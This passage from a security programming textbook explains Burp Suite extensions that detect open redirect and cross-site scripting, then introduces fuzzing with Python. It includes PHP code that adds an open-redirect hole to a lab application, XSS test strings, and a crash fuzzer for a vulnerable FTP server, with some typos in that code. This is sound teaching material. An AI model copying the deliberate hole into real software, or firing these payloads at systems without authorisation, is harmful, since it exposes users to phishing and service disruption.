Web applications interface with various components — databases, file systems, third-party services, and more. This provides a wide range of potential vulnerabilities for hackers to explore and exploit, from SQL injection to cross-site scripting. Many web applications process and store sensitive data, including personal details, credit card numbers, medical records, and more. Gaining unauthorized access to this data can be financially lucrative or provide leverage for other malicious activities.

[Detecting open redirect](#contents.xhtml_sc3_315a)

Open redirect, also known as unvalidated redirects and Forwards, is a security vulnerability that arises when an application incorporates untrusted data into the decision-making process of redirecting users to external websites or resources. Attackers can exploit this to deceive users into visiting malicious websites, thereby potentially compromising their security or data.

When a web application allows users to specify the destination URL to which they should be redirected without adequately validating or sanitizing this input, it can be manipulated to redirect them to an unintended third-party website. Such redirections, while appearing legitimate due to the authentic domain in the original URL, can be used for nefarious purposes such as:

*   Phishing attacks: By redirecting a user to a website that looks identical to a legitimate site, attackers can trick users into entering their credentials, personal information, or other sensitive data.
*   Malware distribution: Attackers can lead users to sites that host malicious content, potentially leading to the automatic download of malware or executing malicious scripts.
*   Bypassing URL-blocking tools: Open redirects can be used to circumvent systems or tools that block or monitor access to certain malicious or prohibited URLs by initially pointing to a legitimate domain.
*   Harming website reputation: By redirecting users to inappropriate or harmful content from a legitimate site, attackers can tarnish the reputation of that site.

Before we write out the extension, we need to configure DVWA to enable open redirect since DVWA does not have that vulnerability. We need to choose a page source file to enable open redirect. We will go to the installation directory /var/www/html/ and choose file (instructions.php) open it, and add that code:

1.  <?php

3.  // Open redirect vulnerability code
4.  if (isset($_GET['redirect'])) {
5.  header('Location: ' . $_GET['redirect']);
6.  exit;
7.  }

Save the file and open the terminal and type # apachectl restart. Now let us see our code:

1.  from burp import IBurpExtender
2.  from burp import IScannerCheck
3.  from burp import IScanIssue
4.  from java.net import URL

6.  class  BurpExtender(IBurpExtender, IScannerCheck):

8.  def  registerExtenderCallbacks(self, callbacks):
9.  self._callbacks = callbacks
10.  self._helpers = callbacks.getHelpers()

12.  callbacks.setExtensionName("Active Open Redirect Detector")
13.  callbacks.registerScannerCheck(self)
14.  return

16.  def  doActiveScan(self, baseRequestResponse, insertionPoint):
17.  # Create a payload that tries to redirect to example.com
18.  payload = "http://google.com"
19.  checkRequest = insertionPoint.buildRequest(payload)
20.  checkResponse = self._callbacks.makeHttpRequest(baseRequestResponse.getHttpService(), checkRequest)

22.  # If we get a redirect response and it directs to our payload (i.e., example.com), we likely have an open redirect
23.  redirectResponse = self._helpers.analyzeResponse(checkResponse.getResponse())
24.  if  300 <= redirectResponse.getStatusCode() <= 399:
25.  headers = redirectResponse.getHeaders()
26.  for header in  headers:
27.  if  "Location: http://google.com"  in  header:
28.  return [CustomScanIssue(
29.  baseRequestResponse.getHttpService(),
30.  self._helpers.analyzeRequest(baseRequestResponse).getUrl(),
31.  [checkResponse],
32.  "Open Redirect Detected",
33.  "The application seems to be vulnerable to an open redirect via the payload: %s" % payload,
34.  "Medium", "Certain"
35.  )]
36.  return []

38.  class  CustomScanIssue(IScanIssue):
39.  def  __init__(self, httpService, url, httpMessages, name, detail, severity, confidence):
40.  self._httpService = httpService
41.  self._url = url
42.  self._httpMessages = httpMessages
43.  self._name = name
44.  self._detail = detail
45.  self._severity = severity
46.  self._confidence = confidence

48.  def  getUrl(self):
49.  return  self._url

51.  def  getIssueName(self):
52.  return  self._name

54.  def  getIssueType(self):
55.  return  0  # Custom issue type

57.  def  getSeverity(self):
58.  return  self._severity

60.  def  getConfidence(self):
61.  return  self._confidence

63.  def  getIssueBackground(self):
64.  return  "Open redirects allow attackers to redirect users from a trusted site to any URL of the attacker's choosing. This can be used in phishing campaigns and other malicious activities."

66.  def  getRemediationBackground(self):
67.  return  "The application should validate and whitelist URLs before redirecting users."

69.  def  getIssueDetail(self):
70.  return  self._detail

72.  def  getRemediationDetail(self):
73.  return  "Ensure that only valid, whitelisted URLs are allowed for redirection."

75.  def  getHttpMessages(self):
76.  return  self._httpMessages

78.  def  getHttpService(self):
79.  return  self._httpService

The import lines import necessary interfaces and classes from the Burp Suite API and Java’s standard library: IBurpExtender is the primary interface for Burp extensions. It provides a method (registerExtenderCallbacks) that all extensions must implement. IScannerCheck provides methods that will be called for each request/response to perform scan checks. IScanIssue defines the issues that are identified by the scanner checks. URL class from the Java standard library is used for handling URLs.

The main class in line 6, BurpExtender, implements IBurpExtender and IScannerCheck interfaces. In line 8, we created a function registerExtenderCallbacks method. This method is called when the extension is loaded. The callbacks object provides numerous methods that extensions can use to interact with Burp Suite. The code sets an extension name. It also registers the current class (self) as a custom scanner check. In line 16, we created another function (doActiveScan method). The method defines a payload [http://google.com](http://google.com/). A new HTTP request is built using the insertion point with the payload. This new request is sent, and the response is checked for redirection. An issue is reported if the redirection is found and it redirects to our payload (that is, [http://google.com](http://google.com/)). Then, the CustomScanIssue class in line 38 implements the IScanIssue interface to represent a detected issue. The __init__ method initializes the issue with various details, like the name of the issue, its severity, confidence, etc. The various methods (like getUrl, getIssueName, and so on) are getters that return specific attributes of the issue when called by Burp Suite. For example, getIssueBackground provides a general description of the open redirect issue. getRemediationBackground provides a general solution to the open redirect issue. Let us load our extension and see the results:

![](images/Figure_12.4.jpg)

Figure 12.4: Open redirect detection in Burp Suite

As we see here in [Figure 12.4](#ch12.xhtml_fig12-4), we have seen open redirect vulnerability has been detected in instruction.php file with certain level.

[Detecting cross-site scripting](#contents.xhtml_sc2_316a)

Cross-site scripting (XSS) is one of the most prevalent security vulnerabilities found in web applications. At its core, XSS allows an attacker to inject malicious scripts into web pages viewed by other users. These scripts are then executed in the victim’s browser, inheriting the trust level of the corresponding website. As a result, a successful XSS attack can lead to a myriad of negative outcomes, from data theft to malicious site redirection.

There are three main types of XSS:

*   Stored XSS (persistent XSS): The injected script is permanently stored on the target server, typically in a database, message forum, visitor log, or comment field. When a user visits the affected page, the malicious script is executed.
*   Reflected XSS (non-persistent XSS): The malicious script is embedded in a URL and reflects off a web server to execute without it being stored. In this scenario, the victim needs to click on a specially crafted link that reflects the attacker’s payload off the web server.
*   DOM-based XSS: The vulnerability exists in the client-side scripts of the web page, specifically in the document object model (DOM). Here, the web page’s client-side scripts write user input directly to the DOM without proper validation or escaping.

XSS attacks can have dire consequences, including:

*   Session hijacking: Attacker can steal session cookies, effectively impersonating the victim.
*   Data theft: Personal data or sensitive information can be sent to the attacker.
*   Phishing: Victims can be tricked into providing their credentials.
*   Malware distribution: Malicious software can be delivered and executed on the victim’s machine.

Let us build our extension that can detect XSS:

1.  from burp import IBurpExtender, IScannerCheck, IScanIssue
2.  from array import array

4.  class  BurpExtender(IBurpExtender, IScannerCheck):

6.  def  registerExtenderCallbacks(self, callbacks):
7.  self._callbacks = callbacks
8.  self._helpers = callbacks.getHelpers()

10.  callbacks.setExtensionName("Potential XSS Detector")
11.  callbacks.registerScannerCheck(self)
12.  return

14.  def  doPassiveScan(self, baseRequestResponse):
15.  # Initialize an empty list to collect issues
16.  issues = []

18.  # Convert response to string
19.  response = baseRequestResponse.getResponse()
20.  response = self._helpers.bytesToString(response)

22.  # Simple payloads to check for reflection
23.  payloads = ["<script>alert(44)</script>", "\"<xss>\"", "'<xss>'"]

25.  for payload in  payloads:
26.  if payload in  response:
27.  issues.append(CustomScanIssue(
28.  baseRequestResponse.getHttpService(),
29.  self._helpers.analyzeRequest(baseRequestResponse).getUrl(),
30.  [self._callbacks.applyMarkers(baseRequestResponse, None, [array('i', (response.index(payload), response.index(payload) + len(payload)))])],
31.  "Potential Cross-Site Scripting",
32.  "The application echoes the value without encoding.",
33.  "High"))

35.  if len(issues) == 0:
36.  return None
37.  return issues

40.  class  CustomScanIssue(IScanIssue):
41.  def  __init__(self, httpService, url, httpMessages, name, detail, severity):
42.  self._httpService = httpService
43.  self._url = url
44.  self._httpMessages = httpMessages
45.  self._name = name
46.  self._detail = detail + "<br/><br/><div style='font-size:10px'>Issue created by Potential XSS Detector extension</div>"
47.  self._severity = severity
48.  return

50.  def  getUrl(self):
51.  return  self._url

53.  def  getIssueName(self):
54.  return  self._name

56.  def  getIssueType(self):
57.  return  0x08000000

59.  def  getSeverity(self):
60.  return  self._severity

62.  def  getConfidence(self):
63.  return  "Certain"

65.  def  getIssueBackground(self):
66.  pass

68.  def  getRemediationBackground(self):
69.  pass

71.  def  getIssueDetail(self):
72.  return  self._detail

74.  def  getRemediationDetail(self):
75.  pass

77.  def  getHttpMessages(self):
78.  return  self._httpMessages

80.  def  getHttpService(self):
81.  return  self._httpService

The first two lines are Burp modules containing interfaces that extensions can implement to extend the functionality of Burp Suite. array module provides a way to handle arrays.

Then we have the main extension class, which BurpExtender class implements IBurpExtender and IScannerCheck interfaces. We have created a function registerExtenderCallbacks. This method is called when the extension is loaded. It is used to register the extension’s name and the functionalities it offers. setExtensionName("Potential XSS Detector"): This sets the extension’s name. registerScannerCheck(self): This registers the extension as a scanner check, which means Burp Suite will use this extension to perform scans. Then, we created the doPassiveScan method. This method is called for each HTTP request-response pair that Burp Suite sees. The response is converted to a string. A list of simple XSS payloads is defined in payloads. For each payload, the method checks if it is present (reflected) in the HTTP response. If a payload is found in the response, an issue is added to the issues list using CustomScanIssue class. The location of the reflected payload is also highlighted. You can add your own payloads.

CustomScanIssue Class: This class implements the IScanIssue interface, which represents an issue identified by the scanner. (__init__ Method). This is the constructor of the CustomScanIssue class. It initializes the class with details about the identified issue, such as the URL, the issue name, details about the vulnerability, its severity, and so on. The following methods are implemented to provide information about the identified issue:

*   getUrl: Returns the URL of the identified issue.
*   getIssueName: Returns the name of the identified issue.
*   getIssueType: Returns an identifier for the issue type (in this case, a constant value is used).
*   getSeverity: Returns the severity of the issue.
*   getConfidence: Returns the confidence level of the identified issue (in this case, "Certain").
*   getIssueDetail: Returns details about the vulnerability.
*   getHttpMessages: Returns the HTTP messages associated with the issue.
*   getHttpService: Returns the HTTP service associated with the issue.

The other methods (getIssueBackground, getRemediationBackground, and getRemediationDetail) are present in the IScanIssue interface but are not implemented in this code. In summary, this extension scans for potential XSS vulnerabilities by checking if specific payloads are reflected in HTTP responses. If they are, an issue is raised in Burp Suite’s scanner results. Let us see our extension results:

![](images/Figure_12.5.jpg)

Figure 12.5: Cross-site scripting extension Burp Suite

As we saw in [Figure 12.5](#ch12.xhtml_fig12-5), our extension script was loaded and could detect cross-site scripting without the payload that we have added in our script.

[Burp Suite Professional](#contents.xhtml_sc2_317a)

Burp Suite Professional, a comprehensive platform for security testing of web applications, allows for the extension of its capabilities through various plugins. These extensions can enhance functionality in numerous areas, including automation, custom scanning, and the integration of external tools. While the specific extensions that will be open or available in your instance of Burp Suite Professional depend on what you choose to install, here are some notable types and examples of extensions you might consider:

*   Automated scanning enhancements:
    *   Turbo Intruder: Allows for powerful, customizable HTTP requests for testing SQL injections, directory traversal, and other vulnerabilities at high speeds.
    *   Retire.js: Integrates with Burp to identify JavaScript libraries with known vulnerabilities in scanned applications.
*   Custom payload generation
    *   Intruder payloads: Enhances the default capabilities of Burp Intruder by adding custom payload lists and generation techniques for advanced testing scenarios.
    *   Logger++: Logs requests and responses for all Burp tools in a single, filterable table, helping with custom analysis and debugging.
*   Data analysis and visualization:
    *   Flow: Provides a real-time graph of HTTP requests to visualize the flow of application traffic, making it easier to analyze the application’s behavior.
    *   Burp Bounty (Scan Check Builder): Enables the creation of custom scan checks, allowing for personalized scanning based on specific payloads and vulnerability indicators.
*   Integration with external tools:
    *   SQLMap Integration: Facilitates the integration of SQLMap, a popular tool for detecting and exploiting SQL injection flaws, directly within the Burp Suite environment.
    *   Jython/PyBurp: Allows for writing Burp Suite extensions in Python, leveraging the power and simplicity of Python for custom tool development.
*   Miscellaneous tools:
    *   CO2: A collection of useful extensions, including tools for SQL injection, SAML, and other testing needs.
    *   Hackvertor: Converts text into various formats, aiding in the creation of obfuscated payloads or decoding data.

[Installing extensions](#contents.xhtml_sc3_318a)

Extensions can be found and installed through the Burp Suite BApp Store, which is accessible within the Burp Suite Professional interface:

1.  Go to the Extender tab in Burp Suite.
2.  Click on the BApp Store tab to browse available extensions.
3.  Select an extension to see its description and installation instructions.

Remember, the availability and functionality of extensions can greatly extend the capabilities of Burp Suite Professional, enabling more thorough and efficient testing of web applications. It is also important to periodically check for new or updated extensions to keep your testing tools current.

[OWASP Zed Attack Proxy](#contents.xhtml_sc2_319a)

The OWASP Zed Attack Proxy (ZAP) will be a good alternative to a free, open-source security tool that is designed for finding vulnerabilities in web applications. Developed under the Open Web Application Security Project (OWASP) umbrella, ZAP is intended for both beginners and experienced security professionals. It offers a comprehensive range of features to help identify security weaknesses within web applications during the development and testing phases, making it a popular choice for security audits and part of the continuous integration/continuous deployment (CI/CD) pipelines.

The key features of ZAP are as follows:

*   Automated scanner: ZAP can automatically scan web applications for a wide range of vulnerabilities, including those listed in the OWASP Top Ten. The scanner is highly configurable, allowing users to adjust its intensity and scope.
*   Manual testing support: Beyond automated scanning, ZAP provides tools for manual penetration testers, such as a traditional proxy for intercepting and modifying HTTP/HTTPS traffic, and various tools for crafting custom attack or test cases.
*   Spider and AJAX Spider: These components help in mapping out the structure of web applications by crawling the content. The AJAX Spider is particularly useful for exploring web applications that make extensive use of JavaScript.
*   Passive scanning: ZAP can passively scan all HTTP/HTTPS traffic that passes through it without actively sending requests that might alter the state of the web application, thus identifying issues with minimal interaction.
*   Active scanning: This is a more aggressive form of testing where ZAP attempts to exploit known vulnerabilities within the application. It sends various inputs to the application to see if it can induce errors or unexpected behavior.
*   Authentication support: ZAP supports various forms of authentication mechanisms, making it possible to test pages and applications that require login.
*   REST API: ZAP includes a REST API, enabling its integration into CI/CD pipelines for automated testing and in development environments for early security feedback.
*   Extensibility through add-ons: The functionality of ZAP can be extended through various add-ons available in the ZAP Marketplace, ranging from additional scanners to integration utilities.

The use cases are as follows:

*   Security auditing: ZAP can be used by security professionals and developers to conduct comprehensive security audits on web applications before deployment.
*   Developer testing: Developers can use ZAP during the development phase to identify and fix security vulnerabilities early in the lifecycle of the application.
*   CI/CD integration: ZAP can be integrated into CI/CD pipelines to ensure continuous security testing of web applications, facilitating the identification and remediation of vulnerabilities in real time.

ZAP is designed with a user-friendly interface and detailed documentation, making it accessible to users with varying levels of expertise in web security. Its wide array of features, combined with the fact that it is actively maintained by a vibrant community, makes ZAP one of the leading tools for web application security testing.

[Conclusion](#contents.xhtml_sc2_320a)

In the first part of this chapter, we started with knowing Burp Suite and how it works and its features, also we have known how to use Jython and to be able to build our extensions. We have got a brief on how to install DVWA to test our extensions. We started with knowing what web application misconfiguration is and its impact moving to how to build an extension to detect cross-origin resource sharing and building a Python script that can detect any sensitive keywords that may be found in the web application.

In the second part, we have learned to build extensions that can detect admin pages and test our credentials to test any default passwords that may exist. In the last section, we learned how to use Burp Suite extension python based to detect Open Redirection and cross-site scripting. We have an overview understanding of Burp Suite Professional and OWASP Zed Attack Proxy capabilities.

[General questions](#contents.xhtml_sc2_321a)

1.  Intruder allows users to manually modify and resend individual HTTP requests and analyze the responses. True/false
2.  Comparer: A tool for performing a side-by-side comparison of two sets of data. True/false
3.  Extender: Provides interfaces to integrate and use Burp extensions. Users can write their own plugins or use third-party plugins to extend Burp’s functionality. True/false
4.  BurSuite allows only to write extension in Python. True/false
5.  Burpsuite supports Python 3.7. True/false
6.  By default, the “Same-Origin Policy” (SOP) prevents web pages from making requests to a different origin than the one that served the web page. True/false

[Programming questions](#contents.xhtml_sc2_322a)

1.  (IBurpExtender). (IScannerCheck) are used for custom scan checks. True/false
2.  getConfidence(): Returns the severity of the issue. True/false
3.  getRemediationBackground(): Returns background information about the issue. True/false
4.  registerExtenderCallbacks: This method is called when the extension is loaded. True/false

[Answers](#contents.xhtml_sc3_322aa)

General Questions:

1.  False
2.  True
3.  True
4.  False
5.  False
6.  True

Programming Questions:

1.  True
2.  False
3.  False
4.  True

[Programming challenge](#contents.xhtml_sc2_323a)

Bob is a penetration tester. He was assigned a project to test web applications in limited time. He wants to build a Burp Suite extension that can detect any possible SQL injections attacks. He also wants to see if PUT and Delete method exist in the web application.

[Further readings](#contents.xhtml_sc2_324a)

*   [https://github.com/digininja/DVWA](https://github.com/digininja/DVWA)
*   [https://www.jython.org/](https://www.jython.org/)
*   [https://portswigger.net/burp/documentation](https://portswigger.net/burp/documentation)
*   [https://portswigger.net/burp/documentation/desktop/extensions/creating](https://portswigger.net/burp/documentation/desktop/extensions/creating)

Join our book’s Discord space

Join the book’s Discord Workspace for Latest updates, Offers, Tech happenings around the world, New Release and Sessions with the Authors:

**[https://discord.bpbonline.com](https://discord.bpbonline.com)**

![](images/fm1.png)

# [CHAPTER 13Fuzzing with Python](#contents.xhtml_ch13a)

[Introduction](#contents.xhtml_sc2_325a)

In the evolving landscape of software development, the assurance of software reliability and security has never been more crucial. With the increasing complexity of systems, traditional testing methods often fall short in uncovering hidden bugs and vulnerabilities. This is where fuzzing, a powerful and dynamic approach to software testing, comes into play.

Fuzzing, at its core, is an automated software testing technique that involves providing invalid, unexpected, or random data as input to a computer program. The primary objective is to find bugs or security vulnerabilities that can be exploited by malicious actors. What sets fuzzing apart is its ability to unearth those rare and obscure errors that conventional testing methods might miss.

Python, with its simplicity and extensive library ecosystem, stands out as an ideal language for implementing fuzzing techniques. Its readability and ease of use allow developers and testers to quickly create and deploy fuzzers, making Python a popular choice in both academic research and industry applications.

In this chapter, we will understand the fundamentals of Python fuzzing and the different types of fuzzing techniques, moving to the advanced fuzzing concepts with Python. In the practical part, we will start with writing basic fuzzers to creating advanced fuzzing scripts that can fuzz network protocols, executables, and web applications.

[Structure](#contents.xhtml_sc2_326a)

In this chapter, we will discuss the following topics:

*   Importance of fuzzing in security testing
*   Fundamentals of Python in fuzzing
*   Types of fuzzing techniques
*   Designing a basic fuzzer in Python
*   Advanced fuzzing concepts with Python
*   Fuzzing network protocols with Python
*   Creating fuzzers for executables
*   Famous tools used in fuzzing executables
*   Fuzzing Windows executables
*   Fuzzing Linux executables
*   Creating fuzzers for web applications
*   Challenges and limitations of fuzzing with Python

[Objectives](#contents.xhtml_sc2_327a)

This chapter aims to provide a comprehensive guide to the world of fuzzing. We will embark on a journey to explore the fundamentals of fuzzing, delve into various fuzzing techniques, and understand how Python can be leveraged to build effective fuzzing tools. Our focus will be not just on the theoretical aspects but also on practical implementations and real-world applications., such as creating fuzzers to target web application and network protocols that will help us to identify different bugs that will help testers to develop different exploits.

[Importance of fuzzing in security testing](#contents.xhtml_sc2_328a)

Fuzzing has emerged as a crucial component in the realm of security testing, playing a pivotal role in fortifying software against malicious attacks. This technique, centered on the injection of malformed or unexpected data into software systems, serves multiple significant purposes in enhancing security:

*   Uncovering hidden vulnerabilities: Traditional testing methods often rely on predefined test cases and scenarios, which might overlook less obvious flaws. Fuzzing introduces an element of randomness and unpredictability, effectively probing the software with a wide range of inputs, including those that are unlikely to be considered in standard tests. This comprehensive approach is instrumental in discovering hidden or unforeseen vulnerabilities, particularly buffer overflows and memory leaks, and handling exceptional conditions.
*   Automated and scalable testing: Fuzzing can be largely automated, making it an efficient tool for testing complex software systems. Automated fuzzers can generate and test millions of inputs, covering more ground than manual testing ever could. This scalability is especially crucial given the increasing complexity and size of modern software applications.
*   Preventing zero-day exploits: Zero-day vulnerabilities, unknown to software vendors until exploited, pose a significant risk. Fuzzing helps in preemptively identifying these vulnerabilities before they are exploited in the wild. By uncovering these flaws early, developers can patch them, significantly reducing the window of opportunity for attackers.
*   Improving software robustness: By rigorously testing how software behaves under abnormal or unexpected conditions, fuzzing aids in developing more robust and resilient applications. This not only enhances security but also improves overall software quality, ensuring better handling of errors and exceptions.
*   Compliance and industry standards: Certain industries, especially those handling sensitive data, require compliance with security standards and regulations. Fuzzing is increasingly recognized and recommended in various security standards and best practices guidelines, underlining its importance in a comprehensive security testing regime.
*   Adapting to evolving threat landscapes: The versatility of fuzzing allows it to adapt to new types of threats and software environments. As cyber threats evolve, fuzzing tools and techniques can be tailored to meet these new challenges, making it a dynamic and future-proof approach to security testing.

[Fundamentals of Python in fuzzing](#contents.xhtml_sc2_329a)

Python, known for its simplicity and powerful library ecosystem, is a popular choice for implementing fuzzing techniques. This section delves into why Python is well-suited for fuzzing and how it can be effectively utilized in this domain. Here are the key concepts:

*   Ease of use and rapid development: Python’s syntax is clean and easy to understand, making it ideal for quickly developing fuzzing tools. Its readability allows both seasoned programmers and those new to fuzzing to quickly write and understand code, reducing the development time and making the debugging process more straightforward.
*   Extensive standard library and third-party modules: Python’s rich set of libraries is a significant advantage. Libraries like requests for web requests, socket for low-level networking, and struct for handling binary data are particularly useful. Additionally, third-party libraries like Scapy for network protocol manipulation and Beautiful Soup for HTML parsing expand Python’s capabilities for more specialized fuzzing tasks.
*   Cross-platform compatibility: Python’s cross-platform nature makes it a versatile tool for fuzzing applications on various operating systems. This universality ensures that fuzzers developed in Python can be used in diverse environments without significant modifications.
*   Support for both scripting and object-oriented programming: Python’s support for different programming paradigms, including both scripting and object-oriented programming, allows for flexibility in the design of fuzzers. Developers can script quick tests or build complex, reusable fuzzing frameworks using object-oriented principles.
*   Efficient data handling and manipulation: Fuzzing often involves generating, manipulating, and analyzing large amounts of data. Python’s data handling capabilities, including support for various data types and structures like lists, sets, and dictionaries, make it adept at managing the data-intensive nature of fuzzing tasks.
*   Community support and resources: Python’s large and active community contributes to an extensive pool of resources, tutorials, and forums. This community support is invaluable for solving problems, sharing knowledge, and finding existing tools and scripts related to fuzzing.
*   Integration with other tools and languages: Python can easily integrate with other languages and tools, which is useful in fuzzing scenarios where Python needs to interact with tools written in C/C++ or other languages. Python’s ctypes and foreign function interfaces allow it to call functions in DLLs or shared libraries, and its various APIs enable integration with a wide range of applications and services.
*   Real-time and automated fuzzing: Python’s capability to script automated tasks makes it suitable for setting up continuous fuzzing processes. This automation is crucial for long-term fuzzing campaigns where real-time monitoring and automated analysis of results are required.
*   Network and web fuzzing: Python’s network and web libraries enable effective fuzzing of network protocols and web applications. Its ability to handle HTTP requests, responses, and various network protocols makes it an excellent choice for these specialized fuzzing domains.

Python’s versatility, coupled with its powerful features, makes it an excellent language for fuzzing. Its ease of use, robust libraries, and ability to handle complex data manipulation tasks allow for the efficient development of effective fuzzing tools and scripts, thereby playing a pivotal role in the discovery of software vulnerabilities.

[Types of fuzzing techniques](#contents.xhtml_sc2_330a)

Fuzzing is a dynamic testing technique that can be categorized into several distinct types, each with its methodologies and applications. Understanding these different types of fuzzing is essential for selecting the appropriate strategy for a given testing scenario. The following table will show us the different types of fuzzing methodology:

| Methodology | Definition and approach | Advantages | Challenges |
| --- | --- | --- | --- |
| Black-box | Treats the software as a closed system, with no knowledge of its internal workings. Test data is randomly generated or mutated and fed into the system to observe its behavior. | It is applicable to any software without requiring access to source code, making it versatile and widely used. | It may be less efficient in finding deeper, more complex bugs due to the lack of insight into the software’s internal logic. |
| White-box | Involves a thorough understanding of the software’s source code. It uses this knowledge to generate test cases that cover a wide range of internal states and paths. | More effective in uncovering complex vulnerabilities, as it can target specific parts of the code. | Requires access to source code and is more resource-intensive due to the complexity of analyzing and understanding the code. |
| Grey-box | A hybrid approach that falls between black-box and white-box fuzzing. It has some knowledge of the internal structures (like memory layout, input formats) but does not require full access to the source code. | Strikes a balance between efficiency and depth of testing, making it a popular choice in many scenarios. | Requires some level of understanding of the software’s inner workings, which may not always be available. |
| Mutation-based | This technique involves taking known good inputs (usually from existing test cases) and mutating them to create new test cases. | Useful for testing how software handles small deviations from valid inputs. | Limited by the quality and variety of the initial input set. |
| Generation-based | In generation-based fuzzing, test inputs are generated from scratch based on a model or specification of valid input formats. | Allows for a more systematic approach to test case generation, potentially covering more input space. | Requires a comprehensive understanding of the input format, which might be complex or not well-documented. |
| Dumb | Dumb fuzzing generates inputs without any knowledge or assumptions about the software’s input format. It is a form of black-box fuzzing with completely random input. | Simple to implement and can be used when little is known about the software. | Less efficient, with a lower probability of finding meaningful bugs. |
| Smart | Smart fuzzing involves crafting inputs that are more likely to trigger certain behaviors or states in the software, based on some intelligence or understanding of the system. | Higher efficiency and effectiveness in finding bugs. | Requires more effort in terms of analysis and understanding of the system under test. |

Table 13.1: Types of fuzzing techniques

Each of these fuzzing techniques has its place in a tester’s toolkit, and the choice of which to use often depends on the specific goals of the testing effort, the nature of the software being tested, and the resources available. A thorough understanding of these techniques enables testers to effectively exploit the strengths of each approach, leading to more robust and secure software.

[Designing a basic fuzzer in Python](#contents.xhtml_sc2_331a)

Before we create our sample fuzzer, we need to set up our fuzzing environment. It will require a Kali machine on a virtual machine for developing and running our fuzzing scripts. The second machine will be Windows 10 for installing our vulnerable software. We need to install some tools on Windows 10 to be able to monitor our vulnerable software behaviors. The tools required are listed below:

*   VirtualBox or VMware: Using virtual machines (VMs) is an excellent way to create a controlled environment. You can set up VMs to run various operating systems and services and then use these as targets for your fuzzing scripts. VMs also provide a layer of isolation from your main operating system, reducing the risk of accidental damage.
*   XAMPP/WAMP: These are cross-platform web server solutions that bundle Apache, MySQL, PHP, and Perl. They are easy to install and can be used to host a local web application that you can target with your fuzzing scripts.
*   Wireshark: While not a service to test against, Wireshark is an essential tool for monitoring network traffic. It can help you analyze the data being sent by your fuzzer and the responses from the target server.
*   Process Explorer: It provides the functionality of Windows Task Manager along with a rich set of features for collecting information about processes running on the user’s system. It can be used as the first step in debugging software or system problems. It is also useful for the running process and confirming the crash during the fuzzing process.
*   Immunity Debugger/Ollydbg: Powerful debugging tools commonly used in the realm of software security, particularly for reverse engineering and analyzing the behavior of executable programs. They play a significant role in fuzzing, primarily in the analysis and debugging phase after a fuzzer has identified potential vulnerabilities.
*   WinDbg: It is a multipurpose debugger for the Microsoft Windows computer operating system, used by developers and IT professionals to debug kernel and user-mode code, analyze crash dumps, and examine the CPU registers as code executes. It supports debugging of applications, drivers, and the Windows kernel, providing a powerful environment for troubleshooting complex software issues.
*   x64dbg: This is an open-source debugger for Windows, designed for analyzing and debugging malware, executables, and reverse engineering binary files. It supports both 32-bit and 64-bit systems, offering a comprehensive graphical user interface and a wide range of features for disassembly, tracing, and breakpoint management.
*   GDB (GNU Debugger): It is a powerful, open-source debugging tool available on many Unix-like systems, used to debug programs written in various programming languages including C and C++. It allows developers to see what is going on inside a program while it executes or what the program was doing at the moment it crashed, providing extensive facilities for tracing and altering the execution of computer programs.
*   IDA Pro: This is a highly advanced, widely used interactive, programmable, extendible, multi-processor disassembler and debugger designed for analyzing binary programs to understand their behavior or to modify them. It supports a multitude of processor architectures and executable formats and is used for reverse engineering, malware analysis, and software debugging.
*   Inside Kali Linux: Install necessary libraries, such as requests for HTTP requests or sockets for TCP/UDP fuzzing. There will be other libraries installed. We will learn about them during the chapter.

Note: We will use vulnerable software’s which will be downloading from its official website or from [https://exploit-db.com](https://exploit-db.com) and also we will make vulnerable codes and test them.

Creating a basic fuzzer in Python involves several key steps, from understanding the target application to writing and executing the fuzzing script. Python’s simplicity and the power of its libraries make it an excellent choice for this task.

[Understanding the target application](#contents.xhtml_sc3_332a)

Before writing a fuzzer, it is important to understand the target application’s input types, expected formats, and behavior. For example, if the target is a web application, understand the expected HTTP requests, parameters, and headers. If the target is FTP, SMT and so on, we should know and understand what inputs are allowed and the program or server expected from the user. Now, we will start to create our first basic script, which will target a well-known vulnerable FTP server (Freefloat FTP Server 1.0), which can be downloaded from: [https://www.exploit-db.com/apps/687ef6f72dcbbf5b2506e80a375377fa-freefloatftpserver.zip](https://www.exploit-db.com/apps/687ef6f72dcbbf5b2506e80a375377fa-freefloatftpserver.zip). It is a simple FTP server that just accepts communication from clients. We just extract the file and open the server. Let us create our first simple Python script that targets the Freefloat FTP Server:

1.  import socket

3.  FTPFuzz = ""

5.  while Ture:
6.  FTPFuzz += "A" * 10
7.  print(f"Fuzzing with {len(FTPFuzz)} bytes»)
8.  s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
9.  s.connect(("192.168.166.131", 21))
10.  s.recv(1024)
11.  s.send(b"USER " + FTPFuzz.encode() + b"\r\n")
12.  s.close()

In the code above, we have used socket module, which provides a way for Python to interact with network services. In line 3 here, an empty string FUZZ is initialized. This variable will be used to build and store the progressively larger fuzzing input. Then we used an infinite loop. It will continuously run the code inside it until the program is manually stopped or crashes. In line 6 each iteration of the loop, 10 "A" characters are appended to the FUZZ string. This means that with each iteration, the fuzzing input grows by 10 bytes. Then we print the current size of the fuzzing payload. Finally, we connect to the remote IP on port 21 and send our payload:

![](images/Figure_13.1.png)

Figure 13.1: Packets display

As we see in [Figure 13.1](#ch13.xhtml_fig13-1), our payload in Wireshark is sent to the remote host, which is 10 * A. We can verify our crash by two methods: simply using Process Explorer to see if the process crashed, or we can open our FreeFloat.exe in Debugger.

![](images/Figure_13.2.png)

Figure 13.2: Immunity Debugger analyze FreeFloat.exe

As we see in [Figure 13.2](#ch13.xhtml_fig13-2), we open FreeFloat.exe in the Immunity Debugger and run from inside the debugger, and then we send our payload. We see Freefloat crashed, and the stack has our payload, which is the A’s we sent. Let us try to create another script that targets a web application. There was one simple HTTP serve in which we discovered a buffer overflow in a GET request before. The software is a small HTTP server) which can be downloaded from here: [https://smallsrv.com/](https://smallsrv.com/) .

Remember, for every application or software you want to test. We need first to understand how the application works and what input is allowed or expected from the user and analyze the application parameters. (Small HTTP server) a simple server that supports many protocols such as (HTTP, DNS, POP3, FTP, and others) Once you execute, it will open a default index on port 80\. We need to create a simple script that tests the GET request, as shown:

![](images/Figure_13.3.png)

Figure 13.3: Simple Python HTTP GET Fuzzer

As we see in the code above, from line 3 to line 5, the script imports necessary components from the requests library, a popular Python library used for making HTTP requests. ConnectionError is imported to handle potential connection errors. urljoin and quote_plus are used to construct the URL for the request. A request is imported with the alias req for convenience.

The script uses a try-except block to handle exceptions that might occur during the execution of the request. url holds the base URL of the web server being tested. term is a string consisting of 1600 "A" characters. This is the payload that will be used to test the server’s handling of long query strings.

